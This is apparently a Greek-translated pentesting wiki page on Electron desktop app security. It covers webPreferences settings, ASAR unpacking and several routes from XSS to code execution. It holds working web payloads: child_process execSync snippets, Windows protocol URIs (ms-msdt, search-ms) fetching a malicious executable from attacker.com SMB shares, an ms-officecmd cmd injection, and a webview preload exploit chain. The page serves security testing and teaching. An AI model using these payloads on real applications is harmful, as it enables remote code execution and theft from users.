# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Εφαρμογές επιφάνειας εργασίας Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Εισαγωγή

Το Electron συνδυάζει μια κύρια διεργασία **Node.js** με αυξημένα προνόμια και διεργασίες απόδοσης **Chromium**. Το Electron δεν είναι πρόγραμμα περιήγησης ιστού: ο κώδικας της εφαρμογής μπορεί σκόπιμα να παρέχει δυνατότητες όπως πρόσβαση στο σύστημα αρχείων και στο shell, επομένως η φόρτωση μη έμπιστου περιεχομένου απαιτεί αυστηρότερο σχεδιασμό των ορίων ασφαλείας από ό,τι ένας συνηθισμένος ιστότοπος.<sup>[[21]](#references)</sup>

Ο κώδικας μιας εφαρμογής Electron συνήθως συσκευάζεται σε αρχείο `.asar`. Αποσυμπιέστε το πριν εξετάσετε τον πηγαίο κώδικα:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Το αρχείο `package.json` της εφαρμογής προσδιορίζει το κύριο σημείο εισόδου της. Αυτό το αρχείο συνήθως δημιουργεί παράθυρα renderer και ορίζει τις ρυθμίσεις `webPreferences` που επηρεάζουν την ασφάλειά τους.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Το Electron έχει δύο κύριους τύπους διεργασιών:

- Κύρια διεργασία (έχει πλήρη πρόσβαση στο NodeJS)
- Διεργασία απόδοσης (η πρόσβασή της στο NodeJS θα πρέπει να είναι περιορισμένη για λόγους ασφαλείας)

![Εφαρμογές επιφάνειας εργασίας Electron - Εισαγωγή: Διεργασία απόδοσης (η πρόσβασή της στο NodeJS θα πρέπει να είναι περιορισμένη για λόγους ασφαλείας)](<../../images/image (182).png>)

Μια **διεργασία απόδοσης** θα είναι ένα παράθυρο του προγράμματος περιήγησης που φορτώνει ένα αρχείο:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

Η **κύρια διεργασία** διαμορφώνει κάθε διεργασία απόδοσης, συνήθως κατά τη δημιουργία ενός `BrowserWindow`. Οι ασφαλείς ρυθμίσεις μειώνουν την πιθανότητα η παραβίαση μιας διεργασίας απόδοσης να οδηγήσει σε εκτέλεση εγγενούς κώδικα, αλλά δεν καθιστούν το μη έμπιστο περιεχόμενο εγγενώς ασφαλές.<sup>[[21]](#references)[[22]](#references)</sup>

Ελέγξτε τουλάχιστον τις παρακάτω προτιμήσεις των διεργασιών απόδοσης:<sup>[[22]](#references)</sup>

- Η **`nodeIntegration`** είναι `false` από προεπιλογή. Η ενεργοποίησή της δίνει στον κώδικα JavaScript της διεργασίας απόδοσης πρόσβαση στα API του Node.js και απενεργοποιεί επίσης το sandbox αυτής της διεργασίας.
- Η **`contextIsolation`** είναι `true` από προεπιλογή. Διαχωρίζει το περιβάλλον JavaScript της σελίδας από το περιβάλλον που χρησιμοποιούν τα preload scripts και τα εσωτερικά στοιχεία του Electron.
- Η **`preload`** δεν έχει προεπιλεγμένη διαδρομή. Ένα διαμορφωμένο preload script εκτελείται πριν από τα scripts της σελίδας και μπορεί να εκθέτει API με αυστηρά περιορισμένο πεδίο εφαρμογής μέσω του `contextBridge`.
- Η **`sandbox`** είναι `true` από προεπιλογή από το Electron 20 και μετά. Περιορίζει την πρόσβαση της διεργασίας απόδοσης στους πόρους του λειτουργικού συστήματος· η ρύθμιση `nodeIntegration: true` την απενεργοποιεί.
- Η **`nodeIntegrationInWorker`** είναι `false` από προεπιλογή και ελέγχει την ενσωμάτωση του Node.js στα Web Workers.
- Η **`nodeIntegrationInSubFrames`** είναι `false` από προεπιλογή.
  - Αν η **`nodeIntegration`** είναι **ενεργοποιημένη**, αυτό θα επέτρεπε τη χρήση των **API του Node.js** σε ιστοσελίδες που **φορτώνονται σε iframes** μέσα σε μια εφαρμογή Electron.
  - Αν η **`nodeIntegration`** είναι **απενεργοποιημένη**, τότε τα preload scripts θα φορτώνονται στο iframe

Παράδειγμα διαμόρφωσης:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Ορισμένα **RCE payloads** από [εδώ](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Διαχείριση αναδυόμενων παραθύρων σε ενσωματωμένες προεπισκοπήσεις

Όταν μια εφαρμογή Electron ενσωματώνει HTML που μπορεί να εκτελέσει scripts και τροποποιεί το `window.open` μόνο στην προεπισκόπηση, ένα νέο θυγατρικό frame μπορεί να εξακολουθεί να παρέχει πρόσβαση σε μια μη τροποποιημένη API αναδυόμενων παραθύρων. Στο αναφερόμενο περιστατικό με τον client ChatGPT Classic, αυτή η κλήση άνοιξε ένα αναδυόμενο παράθυρο χωρίς ενέργεια του χρήστη. Αυτό αφορούσε τον συγκεκριμένο client και η προεπισκόπηση διορθώθηκε αργότερα. Δείτε την [τεχνική αναδυόμενων παραθύρων μέσω θυγατρικού frame](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) για τις προϋποθέσεις του sandbox και ένα παράδειγμα.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Καταγραφή κίνησης

Τροποποιήστε τη διαμόρφωση του start-main και προσθέστε τη χρήση ενός proxy, όπως:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Στατική ιχνηλάτηση του ορίου ASAR προς εγγενή κώδικα με το REA

Το **REA** μπορεί να διαβάσει ένα ASAR ή έναν κατάλογο εφαρμογής που έχει αποσυμπιεστεί, χωρίς να εκτελέσει τον κώδικα αρχικοποίησης JavaScript. Το γράφημα της εφαρμογής που δημιουργεί καταγράφει τα σημεία εισόδου των πακέτων, τα ομαδοποιημένα modules, τις ρυθμίσεις `BrowserWindow` και preload, τα μέλη του `contextBridge`, τις καταχωρίσεις IPC, τα αιτήματα για εγγενή πρόσθετα και τις ταυτότητες των source maps. Αυτό παρέχει ένα σημείο εκκίνησης για την ιχνηλάτηση μιας δυνατότητας που είναι εκτεθειμένη στο renderer έως έναν προνομιούχο handler της κύριας διεργασίας.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Για μια κυριολεκτική συμβολοσειρά χαρακτηριστικού, περάστε ολόκληρη την εγγραφή Evidence ως `application` και αντικαταστήστε το seed με ένα που παρατηρήθηκε στον στόχο:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Η ίδια ροή εργασίας `trace_application_feature` δέχεται επίσης ως αφετηρία ένα παρατηρημένο κυριολεκτικό μέλος API, κανάλι IPC ή module. Ελέγξτε τη διαδρομή του handler που προκύπτει, τους υποψήφιους ελέγχους εγκυρότητας και τη μεταβίβαση στον εγγενή κώδικα σε σχέση με τις θέσεις στον πηγαίο κώδικα που επιστρέφονται. Ένα `invoke` από τον renderer αντιστοιχίζεται μόνο σε έναν μοναδικό υποψήφιο handler `ipcMain.handle`/`handleOnce` στο ίδιο ακριβώς κυριολεκτικό κανάλι· το `send` απαιτεί αντίστοιχα έναν μοναδικό υποψήφιο handler `ipcMain.on`/`once`/`addListener`. Οι δυναμικοί ή διπλότυποι handlers παραμένουν ανεπίλυτοι. Ένα ζητούμενο μέλος `.node` δεν αποτελεί επαληθευμένο εγγενές export· τα αντίστοιχα στοιχεία από Hopper/Ghidra πρέπει να έχουν το ίδιο digest του artifact προτού εξαχθεί αυτό το συμπέρασμα. Η στατική προσπελασιμότητα επίσης δεν αποδεικνύει ότι η διαδρομή εκτελέστηκε.<sup>[[24]](#references)[[25]](#references)</sup>

Για το όριο εμπιστοσύνης μεταξύ renderer και κύριας διεργασίας και τον έλεγχο εγκυρότητας στους handlers, δείτε το [RCE μέσω IPC με Electron contextIsolation](electron-contextisolation-rce-via-ipc.md).

Για περαιτέρω διερεύνηση εγγενούς κώδικα με βάση το εργαλείο ανάλυσης, δείτε τα [Εργαλεία αντίστροφης μηχανικής και βασικές μέθοδοι](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Επιφάνεια επίθεσης των αυτόματων ενημερώσεων του Electron

Για την ακεραιότητα της ροής εκδόσεων, την επαναφορά σε παλαιότερη έκδοση, τη σύγχυση μεταξύ υπογεγραμμένων καναλιών και το TOCTOU σε αρχεία προετοιμασίας, δείτε τα [Όρια εμπιστοσύνης των αυτόματων ενημερώσεων του Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Τοπική έγχυση κώδικα στο Electron

Αν έχετε δυνατότητα τοπικής εγγραφής ή πρόσβαση για instrumentation σε μια εγκατεστημένη εφαρμογή, δείτε την [Τοπική έγχυση κώδικα στο Electron και αλλοίωση snapshots](electron-local-code-injection-and-snapshot-tampering.md) για διαδρομές ASAR/κύριας διεργασίας και V8 snapshots, καθώς και τους συνδέσμους για κάθε λειτουργικό σύστημα.

## RCE: XSS + nodeIntegration

Αν το **nodeIntegration** έχει οριστεί σε **on**, η JavaScript μιας ιστοσελίδας μπορεί εύκολα να χρησιμοποιήσει λειτουργίες του Node.js απλώς καλώντας τη `require()`. Για παράδειγμα, ο τρόπος εκτέλεσης της εφαρμογής calc στα Windows είναι:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Το script που υποδεικνύεται σε αυτή τη ρύθμιση φ**ορτώνεται πριν από τα άλλα scripts στον renderer**, επομένως έχει **απεριόριστη πρόσβαση στα Node APIs**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Επομένως, το script μπορεί να εκθέσει λειτουργίες του Node στις σελίδες:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Αν το `contextIsolation` είναι ενεργοποιημένο, αυτό δεν θα λειτουργήσει**

## RCE: XSS + contextIsolation

Το _**contextIsolation**_ δημιουργεί **ξεχωριστά περιβάλλοντα εκτέλεσης για τα scripts της ιστοσελίδας και τον εσωτερικό κώδικα JavaScript του Electron**, ώστε η εκτέλεση JavaScript στο ένα να μην επηρεάζει το άλλο. Αυτή η λειτουργία είναι απαραίτητη για να εξαλειφθεί η δυνατότητα RCE.

Αν τα περιβάλλοντα εκτέλεσης δεν είναι απομονωμένα, ένας επιτιθέμενος μπορεί να:

1. Εκτελέσει **αυθαίρετη JavaScript στο renderer** (μέσω XSS ή πλοήγησης σε εξωτερικούς ιστότοπους)
2. **Αντικαταστήσει μια ενσωματωμένη μέθοδο** που χρησιμοποιείται στον κώδικα preload ή στον εσωτερικό κώδικα του Electron με δική του συνάρτηση
3. **Προκαλέσει** τη χρήση της **αντικατεστημένης συνάρτησης**
4. RCE;

Υπάρχουν 2 σημεία όπου μπορούν να αντικατασταθούν ενσωματωμένες μέθοδοι: στον κώδικα preload ή στον εσωτερικό κώδικα του Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Παράκαμψη του συμβάντος click

Αν εφαρμόζονται περιορισμοί όταν κάνετε κλικ σε έναν σύνδεσμο, ίσως μπορέσετε να τους παρακάμψετε **κάνοντας κλικ με το μεσαίο κουμπί** αντί για το συνηθισμένο κλικ με το αριστερό κουμπί

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE μέσω του shell.openExternal

Για περισσότερες πληροφορίες σχετικά με αυτά τα παραδείγματα, δείτε τα [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) και [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Κατά τη διάθεση μιας εφαρμογής επιφάνειας εργασίας Electron, είναι κρίσιμο να οριστούν σωστά οι ρυθμίσεις `nodeIntegration` και `contextIsolation`. Έχει διαπιστωθεί ότι, με αυτές τις ρυθμίσεις σε ισχύ, αποτρέπεται αποτελεσματικά η **απομακρυσμένη εκτέλεση κώδικα από την πλευρά του πελάτη (RCE)** που στοχεύει σε preload scripts ή στον εγγενή κώδικα του Electron από την κύρια διεργασία.

Όταν ένας χρήστης αλληλεπιδρά με συνδέσμους ή ανοίγει νέα παράθυρα, ενεργοποιούνται συγκεκριμένοι event listeners, οι οποίοι είναι κρίσιμοι για την ασφάλεια και τη λειτουργικότητα της εφαρμογής:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Αυτοί οι listeners **παρακάμπτονται από την εφαρμογή επιφάνειας εργασίας** ώστε να υλοποιήσει τη δική της **επιχειρησιακή λογική**. Η εφαρμογή αξιολογεί αν ένας σύνδεσμος στον οποίο γίνεται πλοήγηση πρέπει να ανοίξει εσωτερικά ή σε εξωτερικό πρόγραμμα περιήγησης. Αυτή η απόφαση λαμβάνεται συνήθως μέσω μιας συνάρτησης, της `openInternally`. Αν αυτή η συνάρτηση επιστρέψει `false`, αυτό σημαίνει ότι ο σύνδεσμος πρέπει να ανοίξει εξωτερικά, με χρήση της συνάρτησης `shell.openExternal`.

**Ακολουθεί απλοποιημένος ψευδοκώδικας:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Οι βέλτιστες πρακτικές ασφάλειας του Electron JS συνιστούν να μη γίνεται αποδεκτό μη έμπιστο περιεχόμενο από τη συνάρτηση `openExternal`, καθώς αυτό θα μπορούσε να οδηγήσει σε RCE μέσω διαφόρων πρωτοκόλλων. Τα λειτουργικά συστήματα υποστηρίζουν διαφορετικά πρωτόκολλα που ενδέχεται να προκαλέσουν RCE. Για αναλυτικά παραδείγματα και περαιτέρω εξηγήσεις σχετικά με αυτό το θέμα, μπορείτε να ανατρέξετε σε [αυτή την πηγή](https://positive.security/blog/url-open-rce#windows-10-19042), η οποία περιλαμβάνει παραδείγματα πρωτοκόλλων των Windows που μπορούν να αξιοποιηθούν για την εκμετάλλευση αυτής της ευπάθειας.<sup>[[10]](#references)</sup>

Στο macos, η συνάρτηση `openExternal` μπορεί να αξιοποιηθεί για την εκτέλεση αυθαίρετων εντολών, όπως στο `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Παραδείγματα εκμετάλλευσης πρωτοκόλλων των Windows περιλαμβάνουν:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + ευάλωτο preload IPC + shell.openExternal

Αυτή η ευπάθεια περιγράφεται σε **[αυτήν την αναφορά](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

Το **webviewTag** είναι μια **παρωχημένη λειτουργία** που επιτρέπει τη χρήση του **NodeJS** στη **διεργασία renderer** και θα πρέπει να απενεργοποιείται, καθώς επιτρέπει τη φόρτωση ενός script μέσα στο περιβάλλον preload, όπως:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Επομένως, ένας επιτιθέμενος που καταφέρνει να φορτώσει μια αυθαίρετη σελίδα θα μπορούσε να χρησιμοποιήσει αυτή την ετικέτα για να **φορτώσει ένα αυθαίρετο preload script**.

Στη συνέχεια, αυτό το preload script χρησιμοποιήθηκε καταχρηστικά για να καλέσει μια **ευάλωτη υπηρεσία IPC (`skype-new-window`)**, η οποία καλούσε την **`shell.openExternal`** για να επιτύχει RCE:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Ανάγνωση εσωτερικών αρχείων: XSS + contextIsolation

**Η απενεργοποίηση του `contextIsolation` επιτρέπει τη χρήση ετικετών `<webview>`**, παρόμοιων με τις `<iframe>`, για την ανάγνωση και την εξαγωγή τοπικών αρχείων. Το παράδειγμα που παρέχεται δείχνει πώς μπορεί να αξιοποιηθεί αυτή η ευπάθεια για την ανάγνωση του περιεχομένου εσωτερικών αρχείων:<sup>[[2]](#references)</sup>

![RCE: webviewTag + ευάλωτο preload IPC + shell.openExternal - Ανάγνωση εσωτερικών αρχείων: XSS + contextIsolation: Η απενεργοποίηση του contextIsolation επιτρέπει τη χρήση ετικετών, παρόμοιων με άλλες, για...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Επιπλέον, παρουσιάζεται μια άλλη μέθοδος για **την ανάγνωση εσωτερικού αρχείου**, η οποία αναδεικνύει μια κρίσιμη ευπάθεια ανάγνωσης τοπικών αρχείων σε μια εφαρμογή επιφάνειας εργασίας Electron. Περιλαμβάνει την εισαγωγή ενός script για την εκμετάλλευση της εφαρμογής και την εξαγωγή δεδομένων:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + παλιά έκδοση του Chromium**

Αν η έκδοση του **Chromium** που περιλαμβάνεται στην εφαρμογή είναι παλιά και έχει γνωστά τρωτά σημεία, ίσως είναι δυνατό να τα εκμεταλλευτείτε και να μετατρέψετε το XSS σε RCE.<sup>[[20]](#references)</sup>\
Μπορείτε να δείτε ένα παράδειγμα σε αυτό το **άρθρο**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Phishing μέσω XSS με παράκαμψη του regex για εσωτερικά URL**

Αν εντοπίσετε XSS αλλά **δεν μπορείτε να ενεργοποιήσετε RCE ή να υποκλέψετε εσωτερικά αρχεία**, μπορείτε παρ’ όλα αυτά να δοκιμάσετε να **υποκλέψετε διαπιστευτήρια μέσω phishing**.<sup>[[1]](#references)</sup>

Αρχικά, εξετάστε τον κώδικα του frontend για να προσδιορίσετε τι συμβαίνει όταν ανοίγει ένα νέο URL:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Η κλήση της **`openInternally`** καθορίζει αν ένας σύνδεσμος της πλατφόρμας ανοίγει στο **παράθυρο της εφαρμογής για υπολογιστή** ή αν ένας πόρος τρίτου μέρους ανοίγει στο πρόγραμμα περιήγησης του συστήματος.

Αν μπορεί να παρακαμφθεί η κανονική έκφραση της λίστας επιτρεπόμενων URL της συνάρτησης —για παράδειγμα, επειδή οι τελείες σε ένα όνομα κεντρικού υπολογιστή δεν είχαν γίνει escape— ένας επιτιθέμενος θα μπορούσε να εκμεταλλευτεί ένα XSS για να ανοίξει μια πειστική προτροπή εισαγωγής διαπιστευτηρίων σε υποδομή που ελέγχει ο ίδιος:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Πρωτόκολλο `file://`

Όπως αναφέρεται στον [οδηγό ασφάλειας του Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), οι σελίδες που εκτελούνται μέσω **`file://`** έχουν ευρεία πρόσβαση στα αρχεία. Κατά συνέπεια, **ένα XSS μπορεί να χρησιμοποιηθεί για τη φόρτωση οποιωνδήποτε αρχείων** από τον υπολογιστή του χρήστη. Ένα σωστά σχεδιασμένο **προσαρμοσμένο πρωτόκολλο** μπορεί να περιορίσει την πρόσβαση σε ένα συγκεκριμένο σύνολο αρχείων.<sup>[[21]](#references)</sup>

Για μια ξεχωριστή παράκαμψη του πεδίου πρόσβασης σε αρχεία στο περιβάλλον ενός worker, στις προεπισκοπήσεις βοηθών επιφάνειας εργασίας, δείτε τα [όρια εμπιστοσύνης του ενσωματωμένου browser ενός βοηθού AI](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Μονάδα Remote

Η μονάδα Remote του Electron επιτρέπει **στις διεργασίες renderer να έχουν πρόσβαση στα API της κύριας διεργασίας**, διευκολύνοντας την επικοινωνία μέσα σε μια εφαρμογή Electron. Ωστόσο, η ενεργοποίηση αυτής της μονάδας συνεπάγεται σημαντικούς κινδύνους ασφάλειας. Διευρύνει την επιφάνεια επίθεσης της εφαρμογής, καθιστώντας την πιο ευάλωτη σε επιθέσεις όπως το cross-site scripting (XSS).

> [!TIP]
> Παρότι η μονάδα **remote** εκθέτει ορισμένα API της κύριας διεργασίας στις διεργασίες renderer, δεν είναι εύκολο να επιτευχθεί RCE μόνο με την κατάχρηση αυτών των στοιχείων. Ωστόσο, τα στοιχεία αυτά ενδέχεται να εκθέτουν ευαίσθητες πληροφορίες.

> [!WARNING]
> Πολλές εφαρμογές που εξακολουθούν να χρησιμοποιούν τη μονάδα remote το κάνουν με τρόπο που **απαιτεί να είναι ενεργοποιημένο το NodeIntegration** στη διεργασία renderer, κάτι που αποτελεί **τεράστιο κίνδυνο ασφάλειας**.

Η ενσωματωμένη μονάδα `remote` του Electron χαρακτηρίστηκε παρωχημένη και στη συνέχεια αφαιρέθηκε· οι εφαρμογές που εξακολουθούν να χρειάζονται το μοντέλο της μπορούν να χρησιμοποιούν το ξεχωριστό πακέτο `@electron/remote`. Λόγω των επιπτώσεων στην ασφάλεια και την απόδοση, αποφύγετε να εκθέτετε δυνατότητες τύπου remote σε μη έμπιστες διεργασίες renderer.

Με το `@electron/remote`, πρέπει πρώτα να **αρχικοποιηθεί στην κύρια διεργασία**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Η διεργασία renderer μπορεί στη συνέχεια να εισαγάγει αντικείμενα από το module:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

Η **[δημοσίευση ιστολογίου](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** επισημαίνει ορισμένες ενδιαφέρουσες **συναρτήσεις** που εκθέτει το αντικείμενο **`app`** από το remote module:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Επανεκκινεί** την εφαρμογή, **τερματίζοντας** την τρέχουσα διεργασία και **εκκινώντας** μια νέα. Είναι χρήσιμη για **ενημερώσεις της εφαρμογής** ή σημαντικές **αλλαγές κατάστασης**.
- **`app.setAppLogsPath([path])`**  
   - **Ορίζει** ή **δημιουργεί** έναν κατάλογο για την αποθήκευση των **αρχείων καταγραφής της εφαρμογής**. Τα αρχεία καταγραφής μπορούν να **ανακτηθούν** ή να **τροποποιηθούν** μέσω των **`app.getPath()`** ή **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Καταχωρίζει** το τρέχον εκτελέσιμο αρχείο ως **προεπιλεγμένο χειριστή** για ένα συγκεκριμένο **πρωτόκολλο**. Μπορείτε να δώσετε μια **προσαρμοσμένη διαδρομή** και **ορίσματα**, αν χρειάζεται.
- **`app.setUserTasks(tasks)`**  
   - **Προσθέτει** εργασίες στην **κατηγορία Εργασίες** της **Jump List** (στα Windows). Κάθε εργασία μπορεί να ελέγχει πώς **εκκινείται** η εφαρμογή ή ποια **ορίσματα** μεταβιβάζονται.
- **`app.importCertificate(options, callback)`**  
   - **Εισάγει** ένα **πιστοποιητικό PKCS#12** στον **χώρο αποθήκευσης πιστοποιητικών** του συστήματος (μόνο σε Linux). Μια **συνάρτηση επανάκλησης** μπορεί να χρησιμοποιηθεί για τον χειρισμό του αποτελέσματος.
- **`app.moveToApplicationsFolder([options])`**  
   - **Μετακινεί** την εφαρμογή στον **φάκελο Applications** (σε macOS). Βοηθά να εξασφαλιστεί μια **τυπική εγκατάσταση** για τους χρήστες Mac.
- **`app.setJumpList(categories)`**  
   - **Ορίζει** ή **καταργεί** μια **προσαρμοσμένη Jump List** στα **Windows**. Μπορείτε να καθορίσετε **κατηγορίες** για να οργανώσετε τον τρόπο με τον οποίο εμφανίζονται οι εργασίες στον χρήστη.
- **`app.setLoginItemSettings(settings)`**  
   - **Ρυθμίζει** ποια **εκτελέσιμα αρχεία** εκκινούν κατά τη **σύνδεση**, μαζί με τις **επιλογές** τους (μόνο σε macOS και Windows).
  
Παράδειγμα:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>module systemPreferences

Το **κύριο API** για την πρόσβαση στις προτιμήσεις συστήματος και την **εκπομπή συμβάντων συστήματος** στο Electron. Μέθοδοι όπως οι **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** και **setUserDefault** **αποτελούν μέρος** αυτού του module.

**Παράδειγμα χρήσης:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Παρακολουθεί** τις **εγγενείς ειδοποιήσεις του macOS** μέσω του NSDistributedNotificationCenter.  
* Πριν από το **macOS Catalina**, μπορούσατε να υποκλέψετε **όλες** τις κατανεμημένες ειδοποιήσεις περνώντας **nil** στο CFNotificationCenterAddObserver.  
* Μετά το **Catalina / Big Sur**, οι εφαρμογές σε sandbox εξακολουθούν να μπορούν να **εγγράφονται** σε **πολλά συμβάντα** (για παράδειγμα, **κλειδώματα/ξεκλειδώματα οθόνης**, **προσαρτήσεις τόμων**, **δραστηριότητα δικτύου** κ.λπ.) καταχωρίζοντας ειδοποιήσεις **με βάση το όνομα**.

### **getUserDefault / setUserDefault**

